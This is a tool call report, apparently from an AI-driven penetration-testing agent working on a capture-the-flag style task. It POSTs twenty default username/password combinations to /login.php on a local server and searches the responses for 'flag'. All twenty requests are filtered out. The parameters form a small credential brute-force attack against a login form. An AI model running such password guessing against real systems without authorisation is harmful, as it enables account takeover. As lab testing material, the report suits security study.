# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Identifier**: login_brute_force_retry
- **Call ID**: 3EOmkyH7VCs4YHGz7bKySe53PxY

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:8080
body: |-
    username=admin&password=admin
    username=admin&password=password
    username=admin&password=123456
    username=admin&password=beta
    username=admin&password=flag
    username=user&password=admin
    username=user&password=password
    username=user&password=123456
    username=user&password=beta
    username=user&password=flag
    username=beta&password=admin
    username=beta&password=password
    username=beta&password=123456
    username=beta&password=beta
    username=beta&password=flag
    username=test&password=admin
    username=test&password=password
    username=test&password=123456
    username=test&password=beta
    username=test&password=flag
concurrent: 5
content-type: application/x-www-form-urlencoded
delay-seconds: 0
exclude-size: 536-536
https: auto
keyword: flag
max-body-size: 8192
method: POST
paths: |-
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
    /login.php
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 20
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] === Batch Request Summary ===
[info] Total: 20, Success: 0, Filtered: 20, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4058907197.txt
[info] === Batch HTTP Request Results ===
Total Requests: 20
Successful: 0
Filtered: 20
Errors: 0


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
